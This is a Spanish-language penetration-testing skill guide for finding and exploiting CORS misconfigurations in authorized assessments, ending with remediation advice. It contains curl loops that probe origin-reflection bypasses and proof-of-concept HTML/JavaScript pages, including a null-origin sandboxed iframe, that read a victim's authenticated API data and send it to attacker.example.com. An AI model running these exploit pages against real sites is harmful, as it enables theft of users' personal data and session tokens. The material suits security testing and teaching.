---
name: pruebas-de-configuracion-incorrecta-de-cors
description: Identificación y explotación de configuraciones incorrectas de Cross-Origin Resource Sharing
  que permiten el acceso no autorizado a datos entre dominios y el robo de credenciales durante
  evaluaciones de seguridad.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-de-penetracion
- cors
- seguridad-web
- owasp
- politica-del-mismo-origen
- burpsuite
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1003
---

# Pruebas de Configuración Incorrecta de CORS

## Cuándo Usar

- Durante pruebas de penetración autorizadas al evaluar endpoints de API en busca de controles de acceso entre orígenes
- Al probar aplicaciones de página única que realizan solicitudes de API entre orígenes
- Para evaluar si los datos confidenciales pueden exfiltrarse desde la sesión del navegador de una víctima
- Al evaluar arquitecturas de microservicios con múltiples dominios que comparten datos
- Durante auditorías de seguridad de aplicaciones que usan encabezados CORS para comunicación entre dominios

## Requisitos Previos

- **Autorización**: Acuerdo escrito de pruebas de penetración para el objetivo
- **Burp Suite Professional**: Para interceptar y modificar encabezados `Origin`
- **Navegador con DevTools**: Para observar el comportamiento de CORS en un contexto real de navegador
- **Servidor web del atacante**: Para alojar páginas de prueba de concepto (PoC) de explotación de CORS
- **curl**: Para pruebas manuales de encabezados CORS
- **Servidor HTTP de Python**: Para alojar páginas de explotación localmente

## Flujo de Trabajo

### Paso 1: Identificar la Configuración CORS en los Endpoints Objetivo

Verifique todos los endpoints de la API en busca de encabezados de respuesta CORS.

```bash
# Test with a foreign Origin header
curl -s -I \
  -H "Origin: https://evil.example.com" \
  "https://api.target.example.com/api/user/profile"

# Check for CORS headers in response:
# Access-Control-Allow-Origin: https://evil.example.com  (BAD: reflects any origin)
# Access-Control-Allow-Origin: *  (BAD if with credentials)
# Access-Control-Allow-Credentials: true  (allows cookies)
# Access-Control-Allow-Methods: GET, POST, PUT, DELETE
# Access-Control-Allow-Headers: Authorization, Content-Type
# Access-Control-Expose-Headers: X-Custom-Header

# Test multiple endpoints
for endpoint in /api/user/profile /api/user/settings /api/transactions \
  /api/admin/users /api/account/balance; do
  echo "=== $endpoint ==="
  curl -s -I \
    -H "Origin: https://evil.example.com" \
    "https://api.target.example.com$endpoint" | \
    grep -i "access-control"
  echo
done
```

### Paso 2: Probar Reflejo de Origen y Omisión de Validación

Determine cómo el servidor valida el encabezado `Origin`.

```bash
# Test 1: Arbitrary origin reflection
curl -s -I -H "Origin: https://evil.com" \
  "https://api.target.example.com/api/user/profile" | grep -i "access-control-allow-origin"

# Test 2: Null origin
curl -s -I -H "Origin: null" \
  "https://api.target.example.com/api/user/profile" | grep -i "access-control-allow-origin"

# Test 3: Subdomain matching bypass
curl -s -I -H "Origin: https://evil.target.example.com" \
  "https://api.target.example.com/api/user/profile" | grep -i "access-control-allow-origin"

# Test 4: Prefix/suffix matching bypass
curl -s -I -H "Origin: https://target.example.com.evil.com" \
  "https://api.target.example.com/api/user/profile" | grep -i "access-control-allow-origin"

curl -s -I -H "Origin: https://eviltarget.example.com" \
  "https://api.target.example.com/api/user/profile" | grep -i "access-control-allow-origin"

# Test 5: Protocol downgrade
curl -s -I -H "Origin: http://target.example.com" \
  "https://api.target.example.com/api/user/profile" | grep -i "access-control-allow-origin"

# Test 6: Special characters in origin
curl -s -I -H "Origin: https://target.example.com%60.evil.com" \
  "https://api.target.example.com/api/user/profile" | grep -i "access-control-allow-origin"

# Test 7: Wildcard with credentials check
curl -s -I -H "Origin: https://evil.com" \
  "https://api.target.example.com/api/public" | grep -iE "access-control-allow-(origin|credentials)"
# Wildcard (*) + credentials (true) is invalid per spec but some servers misconfigure
```

### Paso 3: Probar el Manejo de Solicitudes Preflight

Evalúe cómo el servidor maneja las solicitudes `OPTIONS` preflight.

```bash
# Send preflight request
curl -s -I -X OPTIONS \
  -H "Origin: https://evil.example.com" \
  -H "Access-Control-Request-Method: PUT" \
  -H "Access-Control-Request-Headers: Authorization, Content-Type" \
  "https://api.target.example.com/api/user/profile"

# Check:
# Access-Control-Allow-Methods: should only list needed methods
# Access-Control-Allow-Headers: should only list needed headers
# Access-Control-Max-Age: preflight cache duration (long = risky)

# Test if dangerous methods are allowed
curl -s -I -X OPTIONS \
  -H "Origin: https://evil.example.com" \
  -H "Access-Control-Request-Method: DELETE" \
  "https://api.target.example.com/api/user/profile" | \
  grep -i "access-control-allow-methods"

# Test if preflight is cached too long
curl -s -I -X OPTIONS \
  -H "Origin: https://evil.example.com" \
  -H "Access-Control-Request-Method: GET" \
  "https://api.target.example.com/api/user/profile" | \
  grep -i "access-control-max-age"
# max-age > 86400 (1 day) allows prolonged abuse after policy change
```

### Paso 4: Crear Prueba de Concepto de Explotación CORS

Construya una página HTML que explote la configuración incorrecta de CORS para robar datos.

```html
<!-- cors-exploit.html - Host on attacker server -->
<html>
<head><title>CORS PoC</title></head>
<body>
<h1>CORS Exploitation Proof of Concept</h1>
<div id="result"></div>
<script>
// Exploit: Read victim's profile data cross-origin
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
  if (xhr.readyState === 4) {
    // Data successfully stolen cross-origin
    document.getElementById('result').innerText = xhr.responseText;

    // Exfiltrate to attacker server
    var exfil = new XMLHttpRequest();
    exfil.open('POST', 'https://attacker.example.com/collect', true);
    exfil.setRequestHeader('Content-Type', 'application/json');
    exfil.send(xhr.responseText);
  }
};
xhr.open('GET', 'https://api.target.example.com/api/user/profile', true);
xhr.withCredentials = true;  // Include victim's cookies
xhr.send();
</script>
</body>
</html>
```

```html
<!-- Exploit using fetch API -->
<script>
fetch('https://api.target.example.com/api/user/profile', {
  credentials: 'include'
})
.then(response => response.json())
.then(data => {
  // Steal sensitive data
  fetch('https://attacker.example.com/collect', {
    method: 'POST',
    body: JSON.stringify(data)
  });
  console.log('Stolen data:', data);
});
</script>
```

### Paso 5: Explotar la Vulnerabilidad de Origen Nulo

Si se permite `Origin: null`, explótela mediante iframes en sandbox.

```html
<!-- null-origin-exploit.html -->
<html>
<body>
<h1>Null Origin CORS Exploit</h1>
<!--
  Sandboxed iframe sends requests with Origin: null
  If server reflects Access-Control-Allow-Origin: null with credentials,
  data can be exfiltrated
-->
<iframe sandbox="allow-scripts allow-top-navigation allow-forms"
  srcdoc="
  <script>
    var xhr = new XMLHttpRequest();
    xhr.onload = function() {
      // Send stolen data to parent or attacker server
      fetch('https://attacker.example.com/collect', {
        method: 'POST',
        body: xhr.responseText
      });
    };
    xhr.open('GET', 'https://api.target.example.com/api/user/profile');
    xhr.withCredentials = true;
    xhr.send();
  </script>
"></iframe>
</body>
</html>

<!-- Alternative: data: URI for null origin -->
<!-- Open in browser: data:text/html,<script>...</script> -->
```

### Paso 6: Probar el Acceso a la Red Interna Mediante CORS

Verifique si CORS permite el acceso desde orígenes internos que podrían aprovecharse mediante XSS.

```bash
# Test internal/development origins
INTERNAL_ORIGINS=(
  "http://localhost"
  "http://localhost:3000"
  "http://localhost:8080"
  "http://127.0.0.1"
  "http://192.168.1.1"
  "http://10.0.0.1"
  "https://staging.target.example.com"
  "https://dev.target.example.com"
  "https://test.target.example.com"
)

for origin in "${INTERNAL_ORIGINS[@]}"; do
  echo -n "$origin: "
  curl -s -I -H "Origin: $origin" \
    "https://api.target.example.com/api/user/profile" | \
    grep -i "access-control-allow-origin" | tr -d '\r'
  echo
done

# If internal origins are allowed and have XSS:
# 1. Find XSS on http://subdomain.target.example.com
# 2. Use XSS to make CORS request to api.target.example.com
# 3. Exfiltrate data via the XSS + CORS chain
```

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| **Política del Mismo Origen** | Modelo de seguridad del navegador que impide que scripts de un origen accedan a datos de otro |
| **CORS** | Mecanismo que permite a los servidores especificar qué orígenes pueden acceder a sus recursos |
| **Reflejo de Origen** | El servidor refleja el encabezado `Origin` de la solicitud en el encabezado de respuesta ACAO (peligroso) |
| **Origen Nulo** | Valor especial de origen proveniente de iframes en sandbox, URI `data:` y redirecciones |
| **Solicitud Preflight** | Solicitud `OPTIONS` enviada antes de ciertas solicitudes entre orígenes para verificar permisos |
| **Solicitudes con Credenciales** | Solicitudes entre orígenes que incluyen cookies, requiriendo encabezados explícitos ACAO + ACAC |
| **CORS con Comodín** | `Access-Control-Allow-Origin: *` permite cualquier origen pero prohíbe credenciales |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **Burp Suite Professional** | Interceptación de solicitudes y modificación de encabezados `Origin` |
| **CORScanner** | Escáner automatizado de configuraciones incorrectas de CORS (`pip install corscanner`) |
| **cors-scanner** | Herramienta de pruebas CORS basada en Node.js |
| **Browser DevTools** | Monitoreo de errores CORS y solicitudes de red en un contexto real de navegador |
| **Python http.server** | Alojamiento de páginas PoC de explotación CORS |
| **OWASP ZAP** | Detección automatizada de configuraciones incorrectas de CORS |

## Escenarios Comunes

### Escenario 1: Reflejo Completo de Origen
La API refleja cualquier encabezado `Origin` en `Access-Control-Allow-Origin` con `Access-Control-Allow-Credentials: true`. Cualquier sitio web puede leer respuestas de API autenticadas y robar datos de usuario.

### Escenario 2: Origen Nulo Permitido
El servidor permite `Origin: null` con credenciales. Mediante un iframe en sandbox, una página atacante envía solicitudes con credenciales a la API y lee los datos de respuesta.

### Escenario 3: Confianza en Comodín de Subdominio
La política CORS permite `*.target.example.com`. Un atacante encuentra XSS en `forum.target.example.com` y lo usa para realizar solicitudes entre orígenes a `api.target.example.com`, robando datos de usuario a través del subdominio de confianza.

### Escenario 4: Omisión de Expresión Regular en la Validación de Origen
El servidor usa la expresión regular `target\.example\.com` para validar orígenes, pero no ancla la expresión regular. `attackertarget.example.com` coincide y se le permite el acceso.

## Formato de Salida

```
## CORS Misconfiguration Finding

**Vulnerability**: CORS Origin Reflection with Credentials
**Severity**: High (CVSS 8.1)
**Location**: All /api/* endpoints on api.target.example.com
**OWASP Category**: A01:2021 - Broken Access Control

### CORS Configuration Observed
| Header | Value |
|--------|-------|
| Access-Control-Allow-Origin | [Reflects request Origin] |
| Access-Control-Allow-Credentials | true |
| Access-Control-Allow-Methods | GET, POST, PUT, DELETE |
| Access-Control-Expose-Headers | X-Auth-Token |

### Origin Validation Results
| Origin Tested | Reflected | Credentials |
|---------------|-----------|-------------|
| https://evil.com | Yes | Yes |
| null | Yes | Yes |
| http://localhost | Yes | Yes |
| https://evil.target.example.com | Yes | Yes |

### Impact
- Any website can read authenticated API responses in victim's browser
- User profile data (email, phone, address) exfiltrable
- Session tokens exposed via X-Auth-Token header
- CSRF protection bypassed (attacker can read and submit anti-CSRF tokens)

### Recommendation
1. Implement a strict allowlist of trusted origins
2. Never reflect arbitrary Origin values in Access-Control-Allow-Origin
3. Do not allow Origin: null with credentials
4. Validate origins with exact string matching, not regex substring matching
5. Set Access-Control-Max-Age to a reasonable value (600 seconds)
```
